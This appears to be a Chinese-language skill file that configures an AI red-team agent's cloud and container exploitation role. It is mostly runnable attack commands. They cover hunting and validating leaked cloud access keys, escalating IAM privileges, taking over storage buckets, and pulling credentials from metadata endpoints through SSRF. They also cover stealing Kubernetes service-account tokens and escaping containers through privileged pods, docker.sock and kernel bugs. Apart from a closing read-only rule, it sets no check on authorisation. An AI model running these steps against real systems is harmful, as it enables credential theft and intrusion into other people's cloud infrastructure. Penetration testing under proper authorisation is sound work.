---
name: cloud-container-attack
description: 云原生攻击面：AK/SK 泄露利用、OSS/S3 桶接管、K8s 未授权与逃逸、容器逃逸、元数据 SSRF
whenToUse: 目标在云上、有 OSS/S3 桶、跑 K8s/Docker，或拿到应用配置里疑似云凭据时
role: exploit
enabled: true
---

# 云原生与容器攻击

云环境的价值不在单台机器，而在**凭据能横向到多少资源**。

## 一、AK/SK 泄露（最高价值入口）

### 1.1 去哪找

| 位置 | 说明 |
| --- | --- |
| 代码仓库（GitHub/Gitee） | 搜 `AKID`、`LTAI`、`accessKey`、`.env` |
| 应用配置文件 | `application.yml`、`config.json`、`.aws/credentials` |
| 环境变量 | `env`、`/proc/<pid>/environ`、`docker inspect` |
| 前端打包产物 | JS 里残留的初始化凭据（常见） |
| CI/CD 日志 | pipeline 日志带出的变量 |

### 1.2 阿里云 AK 验证与利用
```bash
# 先确认 AK 有效性与权限
aliyun configure set --access-key-id <AK> --access-key-secret <SK> --region cn-hangzhou
aliyun sts GetCallerIdentity

# 列资源（按权限逐步试探）
aliyun ecs DescribeInstances --RegionId cn-hangzhou
aliyun oss ls
aliyun rds DescribeDBInstances
aliyun ram ListUsers
```

### 1.3 AWS 侧
```bash
aws sts get-caller-identity
aws s3 ls
aws ec2 describe-instances --region <region>
aws iam list-users
# 有 iam:CreateAccessKey 就能给自己开长期凭据
```

**权限提升路径**：`ram:CreatePolicyVersion` / `iam:AttachUserPolicy` / `iam:PassRole` + `ecs:RunInstances`。

## 二、OSS / S3 桶

```bash
# 直接列桶（公开读）
aliyun oss ls oss://<BUCKET>
aws s3 ls s3://<BUCKET> --no-sign-request

# 桶接管（桶名不存在但被应用引用时）
# 在目标云上注册同名桶 → 应用的上传/下载流量落到你手里
```

常见问题：
- **公开可写**：能上传，配合 CDN 可做钓鱼/挂马
- **桶接管**：应用配置里引用了不存在的桶（旧桶删了但配置没改）
- **备份泄露**：`/backup/`、`/db/` 目录常有数据库全量导出

## 三、元数据 SSRF（从 SSRF 到云凭据）

**这是 SSRF 最有价值的用法**——直接在服务器上拿到临时凭据。

```bash
# AWS
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>

# 阿里云
curl http://100.100.100.200/latest/meta-data/
curl http://100.100.100.200/latest/meta-data/ram/security-credentials/

# 腾讯云
curl http://metadata.tencentyun.com/latest/meta-data/

# GCP（需要 header）
curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/
```

拿到的是**临时凭据（STS Token）**，有效期有限，要尽快用。

## 四、K8s

### 4.1 未授权 API Server
```bash
curl -k https://<TARGET>:6443/api/v1/namespaces
curl -k https://<TARGET>:10250/pods          # kubelet 未授权
```

### 4.2 拿到 Pod 内的 ServiceAccount
```bash
# 容器内默认有 SA token
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace

# 用它打 API Server
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -k -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/<NS>/pods

# 有 create pods 权限 → 挂宿主目录起特权 Pod = 逃逸到节点
```

### 4.3 逃逸到节点
```yaml
# 特权 Pod 示例
spec:
  containers:
  - image: alpine
    securityContext: { privileged: true }
    volumeMounts: [{ name: host, mountPath: /host }]
  volumes: [{ name: host, hostPath: { path: / } }]
```

## 五、容器逃逸（从容器到宿主机）

| 条件 | 手法 |
| --- | --- |
| `privileged: true` | 挂载宿主磁盘：`mount /dev/sda1 /mnt` |
| 挂了 docker.sock | `docker -H unix:///var/run/docker.sock run -v /:/host ...` |
| 有 CAP_SYS_ADMIN | `cgroup release_agent` 逃逸 |
| 宿主内核有洞 | Dirty Pipe / Dirty COW 等 |
| 宿主进程可见 | `nsenter -t <PID> -m -u -i -n -p` |

```bash
# 快速体检
capsh --print | grep -i sys_admin
ls -l /var/run/docker.sock
cat /proc/1/cgroup | head -3
```

## 六、记录与边界

- 每条路径成功调 `redteam_asset_upsert`，provenance 记 `cloud-ak` / `oss-public` / `k8s-unauth` / `container-escape`
- **只做只读探测**：列资源、读配置可以做，**不要**删数据、不要跑 train/run instances 这类产生费用的操作
- 临时凭据记下获取时间与过期时间，避免用过期凭据做无效尝试